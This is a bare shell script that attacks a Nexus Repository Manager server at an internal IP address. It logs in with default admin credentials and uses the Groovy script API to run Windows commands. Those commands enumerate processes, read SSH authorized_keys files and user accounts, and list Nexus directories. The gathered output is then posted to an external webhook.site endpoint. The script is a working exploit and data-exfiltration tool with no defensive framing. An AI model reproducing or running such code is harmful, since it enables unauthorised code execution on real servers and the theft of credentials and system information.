#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R12-START $(hostname) $(date)"
cat > /tmp/mk22003c.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w7", r'''wmic process where "name='java.exe'" get commandline /format:list & tasklist | findstr /i "java mysql ssh node"''', "/tmp/nxw7.json")
mk("artex22003w8", r'''type C:\Users\Longse-Bale\.ssh\authorized_keys & type C:\ProgramData\ssh\administrators_authorized_keys & net user Longse-Bale & net user Administrator''', "/tmp/nxw8.json")
mk("artex22003w9", r'''dir C:\nexus* /b & dir C:\nexus-data /b & dir D:\ /b & sc query state= all | findstr /i nexus''', "/tmp/nxw9.json")
PYEOF
/usr/bin/python3 /tmp/mk22003c.py
for i in 7 8 9; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/dd$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 7 8 9; do
  echo "== WIN$i RUN =="
  curl -s -m 30 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/xx$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3800 /tmp/xx$i; echo
done
} > /tmp/r12a.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r12a.txt "$HOOK/r12-win2" >/dev/null 2>&1
echo "R12-DONE"
echo "ARTEX22003-R12-END"
